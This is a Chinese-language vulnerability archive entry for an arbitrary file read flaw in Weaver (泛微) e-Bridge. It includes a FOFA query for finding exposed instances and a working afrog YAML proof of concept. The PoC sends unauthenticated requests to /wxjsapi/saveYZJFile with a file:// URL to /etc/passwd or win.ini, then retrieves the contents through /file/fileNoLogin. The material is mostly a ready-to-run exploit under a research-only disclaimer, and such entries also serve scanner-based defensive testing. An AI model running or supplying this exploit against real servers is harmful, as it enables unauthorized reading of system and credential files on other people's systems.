---
title: 'weaver-ebridge-file-read: 泛微云桥e-bridge任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: weaver ebridge
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/weaver-ebridge-file-read.yaml
biupoc_url: https://poc.biu.life/ti/hm3H27xqC6lE1-3knUL5nCrZgdVgFbUz4ag0qztE4fakZk5LUJUnihmQRiGtfh2KGMWJJ1npyADxbuorh7UDhVSdNA_qaHWJoebYZGY7fmI-32XlQns13T5Nc0lO
references:
- https://www.cnblogs.com/pursue-security/p/17775878.html
- https://c-hasel.github.io/2022/06/15/%E6%B3%9B%E5%BE%AE%E4%BA%91%E6%A1%A5e-Bridge%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96/
- https://xxh.jlau.edu.cn/info/1013/1614.htm
- https://disk.scan.cm/zlsec/zlsec_info/document/wiki/PeiQi_Wiki/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AE%E4%BA%91%E6%A1%A5%20e-Bridge%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- https://www.saury.net/1350.html
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Bridge%20saveYZJFile%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://blog.csdn.net/Jiajiajiang_/article/details/110390824
- https://blog.csdn.net/qq_36197704/article/details/108980426
- https://www.modb.pro/db/144470
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E6%B3%9B%E5%BE%AEoa/%E6%B3%9B%E5%BE%AE%20E-Bridge%20%E4%BA%91%E6%A1%A5%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96/
- https://baizesec.github.io/bylibrary/%E6%BC%8F%E6%B4%9E%E5%BA%93/01-CMS%E6%BC%8F%E6%B4%9E/%E6%B3%9B%E5%BE%AE/%E6%B3%9B%E5%BE%AE%E4%BA%91%E6%A1%A5e-bridge%20%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E/
---

# weaver-ebridge-file-read: 泛微云桥e-bridge任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hm3H27xqC6lE1-3knUL5nCrZgdVgFbUz4ag0qztE4fakZk5LUJUnihmQRiGtfh2KGMWJJ1npyADxbuorh7UDhVSdNA_qaHWJoebYZGY7fmI-32XlQns13T5Nc0lO) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：weaver ebridge
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

泛微云桥（e-Bridge）是上海泛微公司在”互联网+”的背景下研发的一款用于桥接互联网开放资源与企业信息化系统的系统集成中间件。fofa-query: title=“泛微云桥”

## PoC

```yaml
id: weaver-ebridge-file-read

info:
  name: 泛微云桥e-bridge任意文件读取漏洞
  author: mvhz81
  severity: critical
  description: |
    泛微云桥（e-Bridge）是上海泛微公司在”互联网+”的背景下研发的一款用于桥接互联网开放资源与企业信息化系统的系统集成中间件。
    fofa-query: title=“泛微云桥”
  reference:
    - https://mrxn.net/Infiltration/323.html

rules:
    linux0:
        request:
            method: GET
            path: /wxjsapi/saveYZJFile?fileName=test&downloadUrl=file:///etc/passwd&fileExt=txt
        expression: response.status == 200 && response.content_type.contains("json") && response.body.bcontains(b"id")
        output:
            search: '"\\\"id\\\"\\:\\\"(?P<var>.+?)\\\"\\,".bsubmatch(response.body)'
            var: search["var"]
    linux1:
        request:
            method: GET
            path: /file/fileNoLogin/{{var}}
        expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
    windows0:
        request:
            method: GET
            path: /wxjsapi/saveYZJFile?fileName=test&downloadUrl=file:///c://windows/win.ini&fileExt=txt
        expression: response.status == 200 && response.content_type.contains("json") && response.body.bcontains(b"id")
        output:
            search: '"\\\"id\\\"\\:\\\"(?P<var>.+?)\\\"\\,".bsubmatch(response.body)'
            var: search["var"]
    windows1:
        request:
            method: GET
            path: /file/fileNoLogin/{{var}}
        expression: response.status == 200 && (response.body.bcontains(b"for 16-bit app support") || response.body.bcontains(b"[extensions]"))
expression: linux0() && linux1() || windows0() && windows1()
```

独立文件：[`pocs/2025/2025_weaver-ebridge-file-read-泛微云桥e-bridge任意文件读取漏洞.yaml`](../../pocs/2025/2025_weaver-ebridge-file-read-泛微云桥e-bridge任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/weaver-ebridge-file-read.yaml
- https://www.cnblogs.com/pursue-security/p/17775878.html
- https://c-hasel.github.io/2022/06/15/%E6%B3%9B%E5%BE%AE%E4%BA%91%E6%A1%A5e-Bridge%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96/
- https://xxh.jlau.edu.cn/info/1013/1614.htm
- https://disk.scan.cm/zlsec/zlsec_info/document/wiki/PeiQi_Wiki/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AE%E4%BA%91%E6%A1%A5%20e-Bridge%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- https://www.saury.net/1350.html
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Bridge%20saveYZJFile%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://blog.csdn.net/Jiajiajiang_/article/details/110390824
- https://blog.csdn.net/qq_36197704/article/details/108980426
- https://www.modb.pro/db/144470
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E6%B3%9B%E5%BE%AEoa/%E6%B3%9B%E5%BE%AE%20E-Bridge%20%E4%BA%91%E6%A1%A5%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96/
- https://baizesec.github.io/bylibrary/%E6%BC%8F%E6%B4%9E%E5%BA%93/01-CMS%E6%BC%8F%E6%B4%9E/%E6%B3%9B%E5%BE%AE/%E6%B3%9B%E5%BE%AE%E4%BA%91%E6%A1%A5e-bridge%20%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E/
